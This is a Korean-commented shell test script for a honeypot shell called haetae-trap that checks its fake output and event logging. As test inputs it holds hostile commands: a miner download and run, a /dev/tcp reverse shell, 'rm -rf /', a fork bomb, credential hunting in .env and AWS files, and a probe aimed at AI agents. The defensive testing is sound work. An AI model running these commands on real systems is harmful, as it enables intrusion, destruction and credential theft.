#!/bin/sh
# make trap-test — haetae-trap 완료 기준 (LLM 없이, 데몬 없이 → 스풀 파일). 시나리오 S0·S5·S6·S8 일부
cd "$(dirname "$0")/.."
export HAETAE_TRAP_DIR=trapdata
rm -rf trapdata/sessions/* trapdata/spool/* trapdata/log/*
fail=0
# 이 데이터 폴더의 msg queue·통계 shm 이름 (glibc ftok = 'T'<<24 | dev 하위 8비트<<16 | inode 하위 16비트)
set -- $(stat -c '%d %i' trapdata)
KEY=$(( (0x54 << 24) | (($1 & 0xff) << 16) | ($2 & 0xffff) ))
ipc_clean() {   # 지난 테스트의 데몬이 남긴 큐가 있으면 이벤트가 스풀 대신 큐로 가므로 지운다
  ipcrm -Q "$KEY" 2>/dev/null || true
  rm -f "/dev/shm/haetae_stats_$(printf %x $KEY)" "/dev/shm/sem.haetae_stats_lock_$(printf %x $KEY)"
}
ipc_clean
ok() { echo "ok   $1"; }
bad() { echo "FAIL $1"; fail=1; }
has() { if printf '%s' "$out" | grep -qF -- "$2"; then ok "$1"; else bad "$1 (기대: $2)"; fi; }
spool() { cat trapdata/spool/*.jsonl 2>/dev/null; }

# S0 로컬 기본 동작 (대화형을 파이프로: 프롬프트 없이 줄 단위)
out=$(printf '%s\n' 'pwd' 'ls -la' 'cd /etc && cat hostname' 'cd ../../../.. && pwd' 'cd' 'echo hi > a.txt && cat a.txt' \
  'cat ../../../../../etc/hostname' 'exit' | ./haetae-trap --local --no-llm 2>&1)
has "S0 pwd = 홈" "/home/backup"
has "S0 ls -la 미끼 폴더" "app"
has "S0 cat /etc/hostname (가짜)" "prod-db-02"
printf '%s' "$out" | grep -qx '/' && ok "S0 cd ../.. 는 / 에서 멈춤" || bad "S0 cd ../.. 는 / 에서 멈춤"
has "S0 echo > 파일 → cat" "hi"
[ ! -e a.txt ] && ls trapdata/sessions/*/root/home/backup/a.txt >/dev/null 2>&1 && ok "S0 쓰기는 세션 미끼 폴더에만" || bad "S0 쓰기는 세션 미끼 폴더에만"
for t in session_start '"type":"cmd"' session_end; do spool | grep -q "$t" && ok "S0 스풀 이벤트 $t" || bad "S0 스풀 이벤트 $t"; done

# S6 정체 숨기기
out=$(printf '%s\n' 'echo $SHELL; echo $0; echo $$' 'ls -l /proc/self/exe' 'readlink /proc/self/exe' 'grep backup /etc/passwd' \
  'cat /proc/cpuinfo | head -5' 'ps aux' 'id' 'uname -a' | ./haetae-trap --local --no-llm 2>&1)
has "S6 \$SHELL" "/bin/bash"
has "S6 \$0" "-bash"
has "S6 /proc/self/exe" "-> /usr/bin/bash"
has "S6 passwd의 backup 쉘" "backup:x:1001:1001::/home/backup:/bin/bash"
has "S6 cpuinfo 미끼" "Xeon"
has "S6 ps aux 프로필 + -bash" "-bash"
has "S6 id" "uid=1001(backup)"
has "S6 uname -a" "Linux prod-db-02 5.15.0-91-generic"
printf '%s' "$out" | grep -qi haetae && bad "S6 출력에 haetae 노출" || ok "S6 출력에 haetae 없음"

# S5·S8 위험 명령: 실제 무변화, 이벤트 기록
out=$(printf '%s\n' 'cat app/.env' 'wget http://198.51.100.9/xmrig.tar.gz && chmod +x xmrig.tar.gz && ./xmrig.tar.gz -o pool.example:3333' \
  'rm -rf / --no-preserve-root' 'ls /etc' 'bash -i >& /dev/tcp/1.2.3.4/4444 0>&1' ':(){ :|:& };:' 'sudo -l' 'docker ps' \
  | ./haetae-trap --local --no-llm 2>&1)
has "S5 wget 가짜 진행 표시" "saved ["
has "S5 실행 흉내" "Segmentation fault"
spool | grep -q '"type":"download"' && ok "S5 download 이벤트" || bad "S5 download 이벤트"
has "S8 rm -rf / → 시스템 파일은 Permission denied" "Permission denied"
has "S8 rm 후에도 /etc 남아 있음" "passwd"
[ -f decoy/template/etc/passwd ] && ok "S8 템플릿 무변화" || bad "S8 템플릿 무변화"
spool | grep -q reverse_shell_attempt && ok "S8 리버스 쉘 기록" || bad "S8 리버스 쉘 기록"
has "S8 포크 폭탄 흉내" "fork: retry"
has "sudo (터미널 없음)" "a terminal is required"
has "LLM 없음 → command not found 폴백" "docker: command not found"
has "미끼 .env 카나리" "DB_PASSWORD=Hx9!q2-"
spool | grep '"type":"cmd"' | grep -q '"bait":"/home/backup/app/.env"' && ok "미끼 접근 이벤트(bait)" || bad "미끼 접근 이벤트(bait)"

# 적응형 미끼: 자격증명 탐색 5회 → CRED_HUNT 미끼
printf '%s\n' 'cat app/.env' 'grep -r password /home 2>/dev/null' 'ls -la .aws' 'cat ~/.pgpass' 'find / -name "*.env" 2>/dev/null' \
  'ls -la ~/.aws' 'cat ~/.aws/credentials' | ./haetae-trap --local --no-llm >/tmp/trap_out.$$ 2>&1
out=$(cat /tmp/trap_out.$$); rm -f /tmp/trap_out.$$
spool | grep '"type":"bait"' | grep -q CRED_HUNT && ok "CRED_HUNT 미끼 생성" || bad "CRED_HUNT 미끼 생성"
has "find가 미끼 폴더를 실제로 훑음" "/home/backup/app/.env"
has "생성된 미끼 읽기" "aws_secret_access_key"

# 에이전트가 자주 쓰는 문법: find OR·maxdepth, 존재+미존재 cat, printf, ~ (LLM에 넘기지 않고 미끼 폴더와 일치해야 함)
out=$(printf '%s\n' 'find /home /opt -type f \( -name "*.env" -o -name "*.yml" \) -readable 2>/dev/null' 'find ~ -maxdepth 1 -name "*.sh"' \
  'cat ~/app/config.yml /opt/nope.js 2>/dev/null | head -1' 'printf "%s\n" marker' | ./haetae-trap --local --no-llm 2>&1)
has "find -o 조건" "/opt/webapp/.env"
has "find -maxdepth + ~" "/home/backup/backup.sh"
has "cat 있는 파일 + 없는 파일" "server:"
has "printf" "marker"
out=$(printf '%s\n' "grep -RIlE '(DB|MYSQL)_?(PASS|PASSWORD|USER)' /etc /opt /home 2>/dev/null" 'grep -c -E "^DB_" ~/app/.env' 'grep -o "DB_HOST=[0-9.]*" ~/app/.env' \
  | ./haetae-trap --local --no-llm 2>&1)
has "grep -RIlE 정규식·파일명만" "/home/backup/app/.env"
has "grep -c -E" "5"
has "grep -o" "DB_HOST=10.0.3.21"

out=$(printf '%s\n' "find /home /opt -type f -name '*.env' -readable -exec grep -niHIE 'password|secret' {} + 2>/dev/null" \
  'find ~/app -name "*.yml" -exec head -1 {} \;' | ./haetae-trap --local --no-llm 2>&1)
has "find -exec grep {} +" "/home/backup/app/.env:7:DB_PASSWORD=Hx9!q2-"
has "find -exec head {} ;" "server:"

# 에이전트가 쓰는 셸 제어문 (LLM 없이 미끼 폴더 그대로)
out=$(printf '%s\n' 'for f in /opt/webapp/.env /home/*/app/.env /nope; do [ -f "$f" ] && { printf "== %s\n" "$f"; head -2 "$f"; }; done' \
  'if [ -r ~/app/.env ]; then echo READABLE; else echo NO; fi' 'X=/etc/hostname; cat $X' '[ -d /root ] && echo rootdir || echo none' \
  '! [ -e /nope ] && echo negated' | ./haetae-trap --local --no-llm 2>&1)
has "for + [ -f ] + { }" "== /home/backup/app/.env"
has "for 본문의 head" "NODE_ENV=production"
printf '%s' "$out" | grep -q "== /nope" && bad "없는 파일은 [ -f ]에서 걸러짐" || ok "없는 파일은 [ -f ]에서 걸러짐"
has "if/then/else" "READABLE"
has "변수 대입" "prod-db-02"
has "[ -d ] && ||" "rootdir"
has "! 부정" "negated"
printf '%s' "$out" | grep -q "syntax error" && bad "제어문 syntax error 없음" || ok "제어문 syntax error 없음"

# S2 한 줄 실행 모드: 같은 IP는 같은 세션으로 이어짐, AI 판별 문구 반응
n0=$(ls -d trapdata/sessions/2* | wc -l)
for c in 'id; uname -a; hostname' 'cat /etc/agent-policy' 'cd /tmp && wget http://x/m.sh' 'ls /tmp'; do
  out=$(SSH_CONNECTION="203.0.113.7 50122 10.0.0.2 22" ./haetae-trap -c "$c" --no-llm 2>&1)
done
n1=$(ls -d trapdata/sessions/2* | wc -l)
[ $((n1 - n0)) -eq 1 ] && ok "S2 exec 4회 = 세션 1개" || bad "S2 exec 4회 = 세션 1개 ($((n1 - n0)))"
spool | grep -q '"signal":"policy_probe"' && ok "S2 판별 문구 반응 이벤트" || bad "S2 판별 문구 반응 이벤트"
spool | grep '"mode":"exec"' | grep -q 203.0.113.7 && ok "S2 mode=exec, IP 기록" || bad "S2 mode=exec, IP 기록"
out=$(SSH_CONNECTION="203.0.113.7 50122 10.0.0.2 22" ./haetae-trap -c 'ls /tmp' --no-llm 2>&1)
has "S2 exec 연결 사이 파일시스템 일관 (cd·wget 결과)" "m.sh"

# S8 scp 업로드 시도: 파일명·크기만 기록
printf 'C0644 12 evil.sh\n' | SSH_CONNECTION="198.51.100.4 40000 10.0.0.2 22" SSH_ORIGINAL_COMMAND="scp -t /tmp/" ./haetae-trap >/dev/null 2>&1
spool | grep '"type":"scp"' | grep -q evil.sh && ok "S8 scp 업로드 기록" || bad "S8 scp 업로드 기록"

# 긴 입력 1MB: 잘라서 처리, 쉘 생존
out=$( (head -c 1048576 /dev/zero | tr '\0' 'A'; printf '\necho alive\n') | ./haetae-trap --local --no-llm 2>&1 | tail -1)
has "긴 입력 후 쉘 생존" "alive"

# haetaed: 데몬화·단일 실행·스풀 흡수·큐 수신·카나리 경보·공유메모리 통계·종료
rm -rf trapdata/spool/* trapdata/log/* trapdata/sessions/*
AL=$(mktemp)
echo id | ./haetae-trap --local --no-llm >/dev/null 2>&1          # 데몬 없음 → 스풀
HAETAE_AUTHLOG=$AL ./haetaed; sleep 1
PID=$(cat trapdata/haetaed.pid 2>/dev/null)
[ -n "$PID" ] && [ "$(ps -o tty= -p "$PID" | tr -d ' ')" = "?" ] && ok "데몬: 터미널 없음 (pid $PID)" || bad "데몬: 터미널 없음"
./haetaed 2>&1 | grep -q "already running" && ok "데몬: 두 번째 실행 거부" || bad "데몬: 두 번째 실행 거부"
[ -z "$(ls trapdata/spool)" ] && [ -n "$(ls trapdata/log)" ] && ok "데몬: 시작 시 스풀 흡수" || bad "데몬: 시작 시 스풀 흡수"
SSH_CONNECTION="198.51.100.9 1 2 22" ./haetae-trap --no-llm -c 'cat ~/app/.env' >/dev/null 2>&1; sleep 1
grep -l '"bait":"/home/backup/app/.env"' trapdata/log/*.jsonl >/dev/null 2>&1 && ok "데몬: msg queue로 받아 세션별 저장" || bad "데몬: msg queue로 받아 세션별 저장"
echo "Dec  3 10:00:01 lab sshd[9]: Invalid user app from 198.51.100.9 port 4242" >> "$AL"; sleep 6
grep -q '"type":"canary_used"' trapdata/log/*.jsonl && ok "데몬: auth.log 카나리 감지" || bad "데몬: auth.log 카나리 감지"
printf '/trap_stats\n/exit\n' | ./haetae 2>/dev/null | grep -q "카나리 사용 1" && ok "데몬: 공유메모리 통계 (CLI trap_stats)" || bad "데몬: 공유메모리 통계"
kill -TERM "$PID"; sleep 1
[ ! -f trapdata/haetaed.pid ] && ! kill -0 "$PID" 2>/dev/null && ok "데몬: SIGTERM 정리 종료" || bad "데몬: SIGTERM 정리 종료"
rm -f "$AL"
ipc_clean

[ $fail -eq 0 ] && echo "trap-test: 모두 통과" || { echo "trap-test: 실패 있음"; exit 1; }
